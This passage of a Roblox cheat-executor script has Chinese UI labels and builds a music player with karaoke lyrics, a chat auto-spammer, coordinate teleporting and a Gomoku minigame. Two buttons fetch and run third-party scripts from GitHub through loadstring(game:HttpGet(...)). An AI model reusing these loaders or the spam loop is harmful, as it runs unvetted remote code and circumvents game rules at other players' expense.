        end
        return result
    end

    local function BuildKaraoke(line, pos)
        if not MusicLyricState.Karaoke or type(line.words) ~= "table" or #line.words == 0 then return EscapeRich(line.text) end
        local out = {}
        for _, w in ipairs(line.words) do
            local txt = EscapeRich(w.text)
            local st = w.start or 0
            local fi = st + (w.duration or 0)
            if pos >= fi then table.insert(out, '<font color="#F5F5F8">' .. txt .. "</font>")
            elseif pos >= st then table.insert(out, '<font color="#E01A3F">' .. txt .. "</font>")
            else table.insert(out, '<font color="#777780">' .. txt .. "</font>") end
        end
        return table.concat(out)
    end

    local function LoadLyrics(songId)
        songId = tostring(songId or "")
        if songId == "" then return end
        MusicLyricState.Generation = MusicLyricState.Generation + 1
        local gen = MusicLyricState.Generation
        MusicLyricState.CurrentSongId = songId
        MusicLyricState.Lyrics = {}
        MusicLyricState.CurrentIndex = 0
        MusicLyricState.Loaded = false
        MusicLyricState.FixedCFrame = nil
        MusicLyricState.NextFlashTime = 0
        MusicLyricState.OffsetX = 0
        MusicLyricState.OffsetY = 0
        MusicLyricState.OffsetZ = 0
        task.spawn(function()
            local ok, res = pcall(FetchLyrics, songId)
            if gen ~= MusicLyricState.Generation then return end
            if ok and type(res) == "table" then
                MusicLyricState.Lyrics = res.lyrics or {}
                MusicLyricState.Source = res.source or "LRC"
            else
                MusicLyricState.Lyrics = {}
            end
            MusicLyricState.Loaded = true
            MusicLyricState.CurrentIndex = 0
        end)
    end

    local function ClearLyrics()
        MusicLyricState.Lyrics = {}
        MusicLyricState.CurrentIndex = 0
        MusicLyricState.CurrentSongId = nil
        MusicLyricState.Loaded = false
        MusicLyricState.FixedCFrame = nil
        MusicLyricState.NextFlashTime = 0
        MusicLyricState.OffsetX = 0
        MusicLyricState.OffsetY = 0
        MusicLyricState.OffsetZ = 0
    end

    local Lyric2DGui = Instance.new("ScreenGui")
    Lyric2DGui.Name = "CART3R_2D_LYRICS"
    Lyric2DGui.ResetOnSpawn = false
    Lyric2DGui.IgnoreGuiInset = true
    Lyric2DGui.DisplayOrder = 999999
    Lyric2DGui.Parent = LocalPlayer:WaitForChild("PlayerGui")

    local Lyric2DRoot = Instance.new("Frame")
    Lyric2DRoot.AnchorPoint = Vector2.new(0.5, 1)
    Lyric2DRoot.Position = UDim2.new(0.5, 0, 1, -82)
    Lyric2DRoot.Size = UDim2.new(0.94, 0, 0, 118)
    Lyric2DRoot.BackgroundTransparency = 1
    Lyric2DRoot.Visible = false
    Lyric2DRoot.Parent = Lyric2DGui

    local Lyric2DGlow = Instance.new("TextLabel")
    Lyric2DGlow.BackgroundTransparency = 1
    Lyric2DGlow.Position = UDim2.fromOffset(0, 15)
    Lyric2DGlow.Size = UDim2.new(1, 0, 0, 46)
    Lyric2DGlow.Font = Enum.Font.GothamBold
    Lyric2DGlow.TextSize = 22
    Lyric2DGlow.TextWrapped = true
    Lyric2DGlow.TextXAlignment = Enum.TextXAlignment.Center
    Lyric2DGlow.TextYAlignment = Enum.TextYAlignment.Center
    Lyric2DGlow.TextColor3 = Color3.fromRGB(255, 20, 50)
    Lyric2DGlow.TextTransparency = 0.68
    Lyric2DGlow.Parent = Lyric2DRoot

    local Lyric2DCurrent = Instance.new("TextLabel")
    Lyric2DCurrent.BackgroundTransparency = 1
    Lyric2DCurrent.Position = UDim2.fromOffset(0, 15)
    Lyric2DCurrent.Size = UDim2.new(1, 0, 0, 46)
    Lyric2DCurrent.Font = Enum.Font.GothamBold
    Lyric2DCurrent.TextSize = 22
    Lyric2DCurrent.TextWrapped = true
    Lyric2DCurrent.RichText = true
    Lyric2DCurrent.TextXAlignment = Enum.TextXAlignment.Center
    Lyric2DCurrent.TextYAlignment = Enum.TextYAlignment.Center
    Lyric2DCurrent.TextColor3 = Color3.fromRGB(245, 245, 248)
    Lyric2DCurrent.TextStrokeColor3 = Color3.fromRGB(125, 5, 22)
    Lyric2DCurrent.TextStrokeTransparency = 0.42
    Lyric2DCurrent.ZIndex = 3
    Lyric2DCurrent.Parent = Lyric2DRoot

    local Lyric2DTranslation = Instance.new("TextLabel")
    Lyric2DTranslation.BackgroundTransparency = 1
    Lyric2DTranslation.Position = UDim2.fromOffset(0, 59)
    Lyric2DTranslation.Size = UDim2.new(1, 0, 0, 23)
    Lyric2DTranslation.Font = Enum.Font.GothamMedium
    Lyric2DTranslation.TextSize = 13
    Lyric2DTranslation.TextWrapped = true
    Lyric2DTranslation.TextXAlignment = Enum.TextXAlignment.Center
    Lyric2DTranslation.TextColor3 = Color3.fromRGB(190, 190, 198)
    Lyric2DTranslation.TextStrokeTransparency = 0.65
    Lyric2DTranslation.ZIndex = 3
    Lyric2DTranslation.Parent = Lyric2DRoot

    local Lyric2DNext = Instance.new("TextLabel")
    Lyric2DNext.BackgroundTransparency = 1
    Lyric2DNext.Position = UDim2.fromOffset(0, 83)
    Lyric2DNext.Size = UDim2.new(1, 0, 0, 25)
    Lyric2DNext.Font = Enum.Font.GothamMedium
    Lyric2DNext.TextSize = 13
    Lyric2DNext.TextWrapped = true
    Lyric2DNext.TextXAlignment = Enum.TextXAlignment.Center
    Lyric2DNext.TextColor3 = Color3.fromRGB(125, 125, 135)
    Lyric2DNext.TextStrokeTransparency = 0.75
    Lyric2DNext.ZIndex = 2
    Lyric2DNext.Parent = Lyric2DRoot

    local anchor = Instance.new("Part")
    anchor.Name = "CART3R_3D_LYRIC_ANCHOR"
    anchor.Size = Vector3.new(8, 3, 0.05)
    anchor.Transparency = 1
    anchor.Anchored = true
    anchor.CanCollide = false
    anchor.CanTouch = false
    anchor.CanQuery = false
    anchor.CastShadow = false
    anchor.CFrame = CFrame.new(0, -500, 0)
    anchor.Parent = workspace

    local Lyric3D = {}
    local function buildSurface(face)
        local sg = Instance.new("SurfaceGui")
        sg.Name = "CART3R_IMMERSIVE_LYRICS"
        sg.Adornee = anchor
        sg.Face = face
        sg.AlwaysOnTop = false
        sg.LightInfluence = 0
        sg.SizingMode = Enum.SurfaceGuiSizingMode.FixedSize
        sg.CanvasSize = Vector2.new(900, 320)
        sg.Enabled = false
        sg.Parent = anchor

        local root = Instance.new("Frame")
        root.BackgroundTransparency = 1
        root.Size = UDim2.fromScale(1, 1)
        root.Parent = sg
        local scale = Instance.new("UIScale")
        scale.Scale = 1
        scale.Parent = root

        local current = Instance.new("TextLabel")
        current.BackgroundTransparency = 1
        current.AnchorPoint = Vector2.new(0.5, 0.5)
        current.Position = UDim2.fromScale(0.5, 0.45)
        current.Size = UDim2.fromScale(0.96, 0.38)
        current.Font = Enum.Font.GothamBold
        current.Text = ""
        current.TextColor3 = Color3.fromRGB(245, 245, 248)
        current.TextStrokeColor3 = Color3.fromRGB(12, 12, 16)
        current.TextStrokeTransparency = 0.20
        current.TextScaled = true
        current.RichText = true
        current.ZIndex = 3
        current.Parent = root

        local trans = Instance.new("TextLabel")
        trans.BackgroundTransparency = 1
        trans.AnchorPoint = Vector2.new(0.5, 0.5)
        trans.Position = UDim2.fromScale(0.5, 0.69)
        trans.Size = UDim2.fromScale(0.82, 0.15)
        trans.Font = Enum.Font.GothamMedium
        trans.Text = ""
        trans.TextColor3 = Color3.fromRGB(205, 205, 212)
        trans.TextStrokeColor3 = Color3.fromRGB(10, 10, 12)
        trans.TextStrokeTransparency = 0.38
        trans.TextScaled = true
        trans.ZIndex = 3
        trans.Parent = root

        local nxt = Instance.new("TextLabel")
        nxt.BackgroundTransparency = 1
        nxt.AnchorPoint = Vector2.new(0.5, 0.5)
        nxt.Position = UDim2.fromScale(0.5, 0.86)
        nxt.Size = UDim2.fromScale(0.78, 0.11)
        nxt.Font = Enum.Font.Gotham
        nxt.Text = ""
        nxt.TextColor3 = Color3.fromRGB(155, 155, 165)
        nxt.TextStrokeColor3 = Color3.fromRGB(8, 8, 10)
        nxt.TextStrokeTransparency = 0.55
        nxt.TextScaled = true
        nxt.ZIndex = 2
        nxt.Parent = root

        return { Surface = sg, Root = root, Scale = scale, Current = current, Translation = trans, Next = nxt }
    end
    Lyric3D.Front = buildSurface(Enum.NormalId.Back)
    Lyric3D.Back = buildSurface(Enum.NormalId.Front)

    RunService.RenderStepped:Connect(function(dt)
        local cam = workspace.CurrentCamera
        if not cam then return end
        local sound = MusicService.CurrentSound
        local lyrics = MusicLyricState.Lyrics or {}
        local hasSong = MusicLyricState.CurrentSongId ~= nil
        local pos = sound and (tonumber(sound.TimePosition) or 0) or 0
        local idx = FindActiveLine(lyrics, pos)

        if MusicLyricState.Enabled2D and hasSong then
            Lyric2DRoot.Visible = true
            if not MusicLyricState.Loaded then
                Lyric2DCurrent.Text = "歌词加载中..."
                Lyric2DGlow.Text = ""
                Lyric2DTranslation.Text = ""
                Lyric2DNext.Text = ""
            elseif idx <= 0 then
                Lyric2DCurrent.Text = "♪"
                Lyric2DGlow.Text = "♪"
                Lyric2DTranslation.Text = ""
                Lyric2DNext.Text = lyrics[1] and tostring(lyrics[1].text or "") or ""
            else
                local line = lyrics[idx]
                local nxt = lyrics[idx + 1]
                Lyric2DCurrent.Text = BuildKaraoke(line, pos)
                Lyric2DGlow.Text = tostring(line.text or "")
                if MusicLyricState.ShowTranslation and line.translation and line.translation ~= "" then
                    Lyric2DTranslation.Text = tostring(line.translation)
                    Lyric2DTranslation.Visible = true
                else
                    Lyric2DTranslation.Text = ""
                    Lyric2DTranslation.Visible = false
                end
                Lyric2DNext.Text = nxt and tostring(nxt.text or "") or ""
            end
        else
            Lyric2DRoot.Visible = false
        end

        if not MusicLyricState.Enabled3D or not hasSong then
            Lyric3D.Front.Surface.Enabled = false
            Lyric3D.Back.Surface.Enabled = false
            return
        end
        Lyric3D.Front.Surface.Enabled = true
        Lyric3D.Back.Surface.Enabled = true

        if not MusicLyricState.Loaded then return end

        local camPos = cam.CFrame.Position
        local camLook = cam.CFrame.LookVector
        local camRight = cam.CFrame.RightVector

        local function makeDesired(offsetX, offsetY, offsetZ)
            local p = camPos + camLook * ((MusicLyricState.Distance or 10) + (offsetZ or 0)) + camRight * (offsetX or 0) + Vector3.new(0, -0.15 + (offsetY or 0), 0)
            return CFrame.lookAt(p, p + camLook * 100) * CFrame.Angles(0, math.pi, 0)
        end

        if MusicLyricState.Mode == "跟随视角" then
            anchor.CFrame = makeDesired(0, 0, 0)
        elseif MusicLyricState.Mode == "固定跟随" then
            if os.clock() >= (MusicLyricState.NextFlashTime or 0) then
                MusicLyricState.OffsetX = math.random(-22, 22) / 10
                MusicLyricState.OffsetY = math.random(-10, 10) / 10
                MusicLyricState.OffsetZ = math.random(-10, 15) / 10
                MusicLyricState.FixedCFrame = makeDesired(MusicLyricState.OffsetX, MusicLyricState.OffsetY, MusicLyricState.OffsetZ)
                MusicLyricState.LastLineChange = os.clock()
                MusicLyricState.NextFlashTime = os.clock() + 3
            end
            anchor.CFrame = MusicLyricState.FixedCFrame or makeDesired(0, 0, 0)
        else
            if not MusicLyricState.FixedCFrame then
                MusicLyricState.FixedCFrame = makeDesired(0, 0, 0)
            end
            anchor.CFrame = MusicLyricState.FixedCFrame
        end

        local since = os.clock() - (MusicLyricState.LastLineChange or 0)
        local flash = 1
        if since < 0.18 then
            flash = 1 + (1 - since / 0.18) * 0.12
        end

        local text = idx > 0 and BuildKaraoke(lyrics[idx], pos) or "♪"
        local transText = idx > 0 and lyrics[idx].translation or ""
        local nextText = (idx > 0 and lyrics[idx + 1] and tostring(lyrics[idx + 1].text or "")) or ""
        for _, sf in ipairs({Lyric3D.Front, Lyric3D.Back}) do
            sf.Current.Text = text
            sf.Translation.Text = (MusicLyricState.ShowTranslation and transText) and tostring(transText) or ""
            sf.Translation.Visible = sf.Translation.Text ~= ""
            sf.Next.Text = nextText
            sf.Scale.Scale = (MusicLyricState.Scale or 100) / 100 * flash
        end
    end)

    sectionNetease = tabMusic:Section({ Name = "网易云音乐", SubName = "搜索 · 播放 · 2D/3D 歌词", Logo = "83701039519151", Collapsible = true, Collapsed = true })
    local neSearchValue, neResults, neSelectedId, neSelectedName, neVolume, neDropdown = "", {}, nil, "", 0.8, nil

    sectionNetease:Textbox({ Name = "搜索关键词", Placeholder = "歌名 / 歌手", Callback = function(v) neSearchValue = tostring(v or "") end })
    sectionNetease:Button({
        Name = "搜索",
        Callback = function()
            if neSearchValue == "" then return end
            local list = MusicService.Search(neSearchValue, 10)
            neResults = list
            local opts = {}
            for _, s in ipairs(list) do table.insert(opts, s.name .. " - " .. s.artist .. " [" .. s.id .. "]") end
            if #opts == 0 then opts = { "无结果" } end
            if neDropdown and neDropdown.Refresh then pcall(function() neDropdown.Refresh(opts) end) end
        end,
    })
    neDropdown = sectionNetease:Dropdown({
        Name = "搜索结果",
        Options = { "先搜索" },
        Callback = function(val)
            if type(val) ~= "string" then return end
            local id = val:match("%[(%d+)%]")
            if not id then return end
            neSelectedId = id
            for _, s in ipairs(neResults) do if s.id == id then neSelectedName = s.name .. " - " .. s.artist break end end
        end,
    })
    if neDropdown and neDropdown.Refresh then pcall(function() neDropdown.Refresh({ "先搜索" }) end) end
    sectionNetease:Slider({ Name = "音量", Value = { Min = 0, Max = 100, Default = 80 }, Callback = function(v) neVolume = (tonumber(v) or 80) / 100 end })
    sectionNetease:Button({
        Name = "播放选中",
        Callback = function()
            if not neSelectedId then return end
            MusicLyricState.CurrentSongId = tostring(neSelectedId)
            MusicLyricState.CurrentTitle = neSelectedName
            LoadLyrics(neSelectedId)
            MusicService.PlayAsync(neSelectedId, neVolume)
        end,
    })
    sectionNetease:Button({ Name = "停止", Callback = function() MusicService.Stop(); ClearLyrics() end })
    sectionNetease:Divider({ Name = "歌词追踪设置" })
    sectionNetease:Toggle({ Name = "启用 2D 屏幕歌词", Value = true, Callback = function(v) MusicLyricState.Enabled2D = v end })
    sectionNetease:Toggle({ Name = "启用 3D 悬浮歌词", Value = true, Callback = function(v)
        MusicLyricState.Enabled3D = v
        if not v then Lyric3D.Front.Surface.Enabled = false; Lyric3D.Back.Surface.Enabled = false end
    end })
    local neModeDropdown = sectionNetease:Dropdown({
        Name = "3D 歌词位置模式",
        Options = { "跟随视角", "固定跟随", "世界固定" },
        Callback = function(v)
            MusicLyricState.Mode = v
            MusicLyricState.FixedCFrame = nil
            MusicLyricState.NextFlashTime = 0
            MusicLyricState.OffsetX = 0
            MusicLyricState.OffsetY = 0
            MusicLyricState.OffsetZ = 0
        end,
    })
    if neModeDropdown and neModeDropdown.Refresh then
        pcall(function() neModeDropdown.Refresh({ "跟随视角", "固定跟随", "世界固定" }) end)
    end
    sectionNetease:Slider({ Name = "3D 歌词距离", Value = { Min = 6, Max = 20, Default = 10 }, Callback = function(v) MusicLyricState.Distance = tonumber(v) or 10 end })
    sectionNetease:Slider({ Name = "3D 歌词大小", Value = { Min = 65, Max = 150, Default = 100 }, Callback = function(v) MusicLyricState.Scale = tonumber(v) or 100 end })
    sectionNetease:Toggle({ Name = "逐字卡拉 OK", Value = true, Callback = function(v) MusicLyricState.Karaoke = v end })
    sectionNetease:Toggle({ Name = "显示翻译歌词", Value = true, Callback = function(v) MusicLyricState.ShowTranslation = v end })
end, function(err)
    warn("[CART3R Music Error] " .. tostring(err))
end)
local tabAutoChat = Soundify(Window:Tab("自动发言", "83701039519151"))
local function sendMessage(msg)
    pcall(function()
        if TextChatService and TextChatService.ChatInputBarConfiguration then
            if TextChatService.TextChannels then
                local generalChannel = TextChatService.TextChannels.RBXGeneral
                if generalChannel then generalChannel:SendAsync(msg); return end
            end
        end
        if game:GetService("ReplicatedStorage"):FindFirstChild("DefaultChatSystemChatEvents") then
            local chatEvents = game:GetService("ReplicatedStorage"):FindFirstChild("DefaultChatSystemChatEvents")
            local sayMessageRequest = chatEvents:FindFirstChild("SayMessageRequest")
            if sayMessageRequest then sayMessageRequest:FireServer(msg, "All"); return end
        end
    end)
end
local sectionCustomChat = tabAutoChat:Section({ Name = "自定义发言", SubName = "自动发送消息", Logo = "83701039519151", Collapsible = true, Collapsed = true })
local customChatText = ""
local autoChatEnabled = false
local chatRepeatCount = 1
sectionCustomChat:Textbox({ Name = "输入要发送的内容", Placeholder = "输入发言内容...", Callback = function(v) customChatText = v end })
sectionCustomChat:Slider({ Name = "发送次数 (1-100次)", Value = { Min = 1, Max = 100, Default = 1 }, Rounding = 0, Callback = function(v) chatRepeatCount = v end })
sectionCustomChat:Toggle({ Name = "自动一直发言", Value = false, Callback = function(v)
    autoChatEnabled = v
    if v then
        if customChatText == "" then autoChatEnabled = false; return end
        task.spawn(function()
            while autoChatEnabled do
                pcall(function() sendMessage(customChatText) end)
                task.wait(0.5)
            end
        end)
    end
end })

Window:TabDivider()

local tabFunNew = Soundify(Window:Tab("有趣内容", "83701039519151"))
local sectionDanmaku = tabFunNew:Section({ Name = "全屏弹幕", SubName = "屏幕跑马灯，防重叠", Logo = "83701039519151", Collapsible = true, Collapsed = true })
local danmakuText = "款脚本太厉害了"
sectionDanmaku:Textbox({ Name = "输入弹幕文字", Placeholder = "输入要发送的弹幕...", Callback = function(v) danmakuText = v end })
sectionDanmaku:Button({ Name = "发送弹幕", Callback = function()
    if danmakuText == "" then return end
    CreateDanmaku(danmakuText)
end })
sectionDanmaku:Toggle({ Name = "自动弹幕 (随机语录)", Value = false, Callback = function(v)
    autoDanmakuEnabled = v
    if v then StartAutoDanmaku() end
end })
local sectionAura = tabFunNew:Section({ Name = "整活光环", SubName = "特效开关，重生自动恢复", Logo = "83701039519151", Collapsible = true, Collapsed = true })
sectionAura:Toggle({ Name = "火焰", Value = false, Callback = function(v) ActiveAuraStates["Fire"] = v; ApplyAllAuras() end })
sectionAura:Toggle({ Name = "新版闪电特效", Value = false, Callback = function(v) ActiveAuraStates["Lightning"] = v; ApplyAllAuras() end })
sectionAura:Toggle({ Name = "彩虹特效", Value = false, Callback = function(v) ActiveAuraStates["Rainbow"] = v; ApplyAllAuras() end })
sectionAura:Toggle({ Name = "黑雾特效", Value = false, Callback = function(v) ActiveAuraStates["Smoke"] = v; ApplyAllAuras() end })
local sectionBeauty = tabFunNew:Section({ Name = "美化 (仅自己可见)", SubName = "隐藏身体部件，重生自动恢复", Logo = "83701039519151", Collapsible = true, Collapsed = true })
sectionBeauty:Toggle({ Name = "免费无头", Value = false, Callback = function(v) beautyToggles.Head = v; ApplyBeauty() end })
sectionBeauty:Toggle({ Name = "免费断腿", Value = false, Callback = function(v) beautyToggles.BreakLegs = v; ApplyBeauty() end })
sectionBeauty:Toggle({ Name = "去掉左手", Value = false, Callback = function(v) beautyToggles.LeftArm = v; ApplyBeauty() end })
sectionBeauty:Toggle({ Name = "去掉右手", Value = false, Callback = function(v) beautyToggles.RightArm = v; ApplyBeauty() end })
sectionBeauty:Toggle({ Name = "去掉左腿", Value = false, Callback = function(v) beautyToggles.LeftLeg = v; ApplyBeauty() end })
sectionBeauty:Toggle({ Name = "去掉右腿", Value = false, Callback = function(v) beautyToggles.RightLeg = v; ApplyBeauty() end })
sectionBeauty:Toggle({ Name = "去掉躯干", Value = false, Callback = function(v) beautyToggles.Torso = v; ApplyBeauty() end })

Window:TabDivider()

local tabTeleport = Soundify(Window:Tab("传送区", "83701039519151"))
local sectionWaypoint = tabTeleport:Section({ Name = "保存点 / 传送", SubName = "复制位置 · 坐标传送 · 保存路径点", Logo = "83701039519151", Collapsible = true, Collapsed = true })
do
    local WP_LocalPlayer = game:GetService("Players").LocalPlayer
    local WAYPOINTS_FILE = FOLDER_NAME .. "/Waypoints.json"
    pcall(function() if isfolder and makefolder and not isfolder(FOLDER_NAME) then makefolder(FOLDER_NAME) end end)
    local Waypoints = {}
    local wpDropdownObj = nil
    local WP_Name_Value = ""
    local WP_Selected_Val = nil
    local TP_Pos_Value = ""
    local function GetRoot(char)
        if not char or typeof(char) ~= "Instance" then return nil end
        return char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso") or char:FindFirstChild("UpperTorso") or char.PrimaryPart
    end
    local function SaveWaypoints()
        pcall(function()
            local data = {}
            for name, cf in pairs(Waypoints) do data[name] = { cf:GetComponents() } end
            writefile(WAYPOINTS_FILE, HttpService:JSONEncode(data))
        end)
    end
    local function LoadWaypoints()
        pcall(function()
            if isfile and isfile(WAYPOINTS_FILE) then
                local data = HttpService:JSONDecode(readfile(WAYPOINTS_FILE))
                if data then
                    for name, comps in pairs(data) do
                        if type(comps) == "table" and #comps == 12 then
                            Waypoints[name] = CFrame.new(unpack(comps))
                        end
                    end
                end
            end
        end)
    end
    LoadWaypoints()
    local function GetWaypointsList()
        local list = {}
        for name, _ in pairs(Waypoints) do table.insert(list, name) end
        table.sort(list)
        if #list == 0 then table.insert(list, "") end
        return list
    end
    local function RefreshWPList()
        if wpDropdownObj then pcall(function() wpDropdownObj.Refresh(GetWaypointsList()) end) end
    end
    sectionWaypoint:Button({ Name = "复制当前位置", Callback = function()
        local root = GetRoot(WP_LocalPlayer.Character)
        if not root then return end
        local pos = root.Position
        local text = string.format("%.2f, %.2f, %.2f", pos.X, pos.Y, pos.Z)
        pcall(function() setclipboard(text) end)
        print("[款脚本] 已复制位置: " .. text)
    end })
    sectionWaypoint:Textbox({ Name = "输入坐标（X, Y, Z）", Placeholder = "例如：100, 50, 200", Callback = function(val) TP_Pos_Value = tostring(val or "") end })
    sectionWaypoint:Button({ Name = "传送到坐标", Callback = function()
        local root = GetRoot(WP_LocalPlayer.Character)
        if not root then return end
        local x, y, z = tostring(TP_Pos_Value):match("([%-%d%.]+)[,%s]+([%-%d%.]+)[,%s]+([%-%d%.]+)")
        if x and y and z then
            root.CFrame = CFrame.new(tonumber(x), tonumber(y), tonumber(z))
        end
    end })
    sectionWaypoint:Divider({ Name = "路径点管理" })
    sectionWaypoint:Textbox({ Name = "路径点名称", Placeholder = "输入路径点名称", Callback = function(val) WP_Name_Value = tostring(val or "") end })
    wpDropdownObj = sectionWaypoint:Dropdown({ Name = "已保存路径点", Options = GetWaypointsList(), Callback = function(val) WP_Selected_Val = val end })
    sectionWaypoint:Button({ Name = "保存当前位置", Callback = function()
        local name = tostring(WP_Name_Value or "")
        if name == "" then return end
        local root = GetRoot(WP_LocalPlayer.Character)
        if root then
            Waypoints[name] = root.CFrame
            SaveWaypoints()
            RefreshWPList()
            WP_Selected_Val = name
        end
    end })
    sectionWaypoint:Button({ Name = "传送到该点", Callback = function()
        local name = WP_Selected_Val
        if not name or name == "" or not Waypoints[name] then return end
        local root = GetRoot(WP_LocalPlayer.Character)
        if root then root.CFrame = Waypoints[name] end
    end })
    sectionWaypoint:Button({ Name = "删除该点", Callback = function()
        local name = WP_Selected_Val
        if not name or name == "" or not Waypoints[name] then return end
        Waypoints[name] = nil
        SaveWaypoints()
        WP_Selected_Val = nil
        RefreshWPList()
    end })
    RefreshWPList()
end

Window:TabDivider()

local tabOtherScripts = Soundify(Window:Tab("其他脚本", "83701039519151"))
local sectionOther = tabOtherScripts:Section({ Name = "通用", SubName = "其他作者脚本", Logo = "83701039519151", Collapsible = true, Collapsed = true })
sectionOther:Button({ Name = "皮脚本", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/xiaopi77/xiaopi77/main/QQ1002100032-Roblox-Pi-script.lua"))() end })
sectionOther:Button({ Name = "叶脚本", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/roblox-ye/QQ515966991/refs/heads/main/ROBLOX-CNVIP-XIAOYE.lua"))() end })
    do
        local function OpenGomokuGame()
            local pg = LocalPlayer:WaitForChild("PlayerGui")
            local old = pg:FindFirstChild("KuanGomokuGui")
            if old then old:Destroy() end
            local diffGui = Instance.new("ScreenGui")
            diffGui.Name = "KuanGomokuDiffGui"
            diffGui.ResetOnSpawn = false
            diffGui.DisplayOrder = 10003
            diffGui.Parent = pg
            local diffPanel = Instance.new("Frame", diffGui)
            diffPanel.Size = UDim2.new(0, 260, 0, 180)
            diffPanel.Position = UDim2.new(0.5, -130, 0.5, -90)
            diffPanel.BackgroundColor3 = Color3.fromRGB(35, 38, 46)
            diffPanel.BorderSizePixel = 0
            Instance.new("UICorner", diffPanel).CornerRadius = UDim.new(0, 10)
            local dStroke = Instance.new("UIStroke", diffPanel)
            dStroke.Color = Color3.fromRGB(0, 200, 255)
            dStroke.Thickness = 1.5
            local dTitle = Instance.new("TextLabel", diffPanel)
            dTitle.Size = UDim2.new(1, 0, 0, 40)
            dTitle.Position = UDim2.new(0, 0, 0, 5)
            dTitle.BackgroundTransparency = 1
            dTitle.Text = "选择 AI 难度"
            dTitle.TextColor3 = Color3.fromRGB(220, 220, 220)
            dTitle.TextSize = 16
            dTitle.Font = Enum.Font.GothamBold
            local StartGomoku
            local function createDiffBtn(text, yPos, mode)
                local btn = Instance.new("TextButton", diffPanel)
                btn.Size = UDim2.new(0, 200, 0, 32)
                btn.Position = UDim2.new(0.5, -100, 0, yPos)
                btn.BackgroundColor3 = Color3.fromRGB(50, 55, 65)
                btn.Text = text
                btn.TextColor3 = Color3.fromRGB(255, 255, 255)
                btn.TextSize = 14
                btn.Font = Enum.Font.GothamBold
                Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 6)
                btn.MouseButton1Click:Connect(function()
                    diffGui:Destroy()
                    if StartGomoku then StartGomoku(mode) end
                end)
            end
            createDiffBtn("简单模式 (3×3 三子连线)", 55, "easy")
            createDiffBtn("困难模式 (6×6 五子连线)", 95, "hard")
            createDiffBtn("极难模式 (8×8 八子连线)", 135, "extreme")
            local closeDiff = Instance.new("TextButton", diffPanel)
            closeDiff.Size = UDim2.new(0, 30, 0, 30)
            closeDiff.Position = UDim2.new(1, -35, 0, 5)
            closeDiff.BackgroundTransparency = 1
            closeDiff.Text = "✕"
            closeDiff.TextColor3 = Color3.fromRGB(255, 100, 100)
            closeDiff.TextSize = 18
            closeDiff.Font = Enum.Font.GothamBold
            closeDiff.MouseButton1Click:Connect(function() diffGui:Destroy() end)
            StartGomoku = function(mode)
                local gui = Instance.new("ScreenGui")
                gui.Name = "KuanGomokuGui"
                gui.ResetOnSpawn = false
                gui.DisplayOrder = 10004
                gui.Parent = pg
                local main = Instance.new("Frame", gui)
                main.AnchorPoint = Vector2.new(0.5, 0.5)
                main.BackgroundColor3 = Color3.fromRGB(35, 35, 40)
                main.BorderSizePixel = 0
                Instance.new("UICorner", main).CornerRadius = UDim.new(0, 10)
                local stroke = Instance.new("UIStroke", main)
                stroke.Color = Color3.fromRGB(0, 200, 255)
                stroke.Thickness = 1.5
                local dragging, dragStart, startPos
                local titleBar = Instance.new("Frame", main)
                titleBar.Size = UDim2.new(1, 0, 0, 40)
                titleBar.BackgroundTransparency = 1
                titleBar.Active = true
                titleBar.Parent = main
                titleBar.InputBegan:Connect(function(input)
                    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
                        dragging = true
                        dragStart = input.Position
                        startPos = main.Position
                    end
                end)
                UserInputService.InputChanged:Connect(function(input)
                    if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
                        local delta = input.Position - dragStart
                        main.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
                    end
                end)
                UserInputService.InputEnded:Connect(function(input)
                    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
                        dragging = false
                    end
                end)
                local title = Instance.new("TextLabel", main)
                title.Size = UDim2.new(1, -40, 0, 30)
                title.Position = UDim2.new(0, 15, 0, 5)
                title.BackgroundTransparency = 1
                local boardSize, winCount
                if mode == "easy" then boardSize, winCount = 3, 3
                elseif mode == "hard" then boardSize, winCount = 6, 5
                else boardSize, winCount = 8, 8 end
                local maxCellSize = 45
                local cellSize = math.min(maxCellSize, 300 / boardSize)
                local boardPixelSize = boardSize * cellSize
                local uiWidth = boardPixelSize + 40
                local uiHeight = boardPixelSize + 120
                main.Size = UDim2.new(0, uiWidth, 0, uiHeight)
                main.Position = UDim2.new(0.5, 0, 0.5, 0)
                title.Text = boardSize .. "×" .. boardSize .. " 棋盘 (" .. winCount .. "子连线获胜)"
                title.TextColor3 = Color3.fromRGB(220, 220, 220)
                title.TextSize = 15
                title.Font = Enum.Font.GothamBold
                title.TextXAlignment = Enum.TextXAlignment.Left
                local statusText = Instance.new("TextLabel", main)
                statusText.Size = UDim2.new(1, -30, 0, 20)
                statusText.Position = UDim2.new(0, 15, 0, 35)
                statusText.BackgroundTransparency = 1
                statusText.Text = "你的回合"
                statusText.TextColor3 = Color3.fromRGB(0, 255, 128)
                statusText.TextSize = 13
                statusText.Font = Enum.Font.GothamMedium
                statusText.TextXAlignment = Enum.TextXAlignment.Left
                local closeBtn = Instance.new("TextButton", main)
                closeBtn.Size = UDim2.new(0, 30, 0, 30)
                closeBtn.Position = UDim2.new(1, -40, 0, 5)
                closeBtn.BackgroundTransparency = 1
                closeBtn.Text = "✕"
                closeBtn.TextColor3 = Color3.fromRGB(255, 100, 100)
                closeBtn.TextSize = 18
                closeBtn.Font = Enum.Font.GothamBold
                closeBtn.MouseButton1Click:Connect(function() gui:Destroy() end)
                local boardFrame = Instance.new("Frame", main)
                boardFrame.Size = UDim2.new(0, boardPixelSize, 0, boardPixelSize)
                boardFrame.Position = UDim2.new(0.5, -boardPixelSize/2, 0, 65)
                boardFrame.BackgroundColor3 = Color3.fromRGB(200, 160, 110)
                boardFrame.BorderSizePixel = 0
                local minBtn = Instance.new("TextButton", main)
                minBtn.Size = UDim2.new(0, 30, 0, 30)
                minBtn.Position = UDim2.new(1, -75, 0, 5)
                minBtn.BackgroundTransparency = 1
                minBtn.Text = "—"
                minBtn.TextColor3 = Color3.fromRGB(150, 150, 150)
                minBtn.TextSize = 18
                minBtn.Font = Enum.Font.GothamBold
                local isMinimized = false
                minBtn.MouseButton1Click:Connect(function()
                    isMinimized = not isMinimized
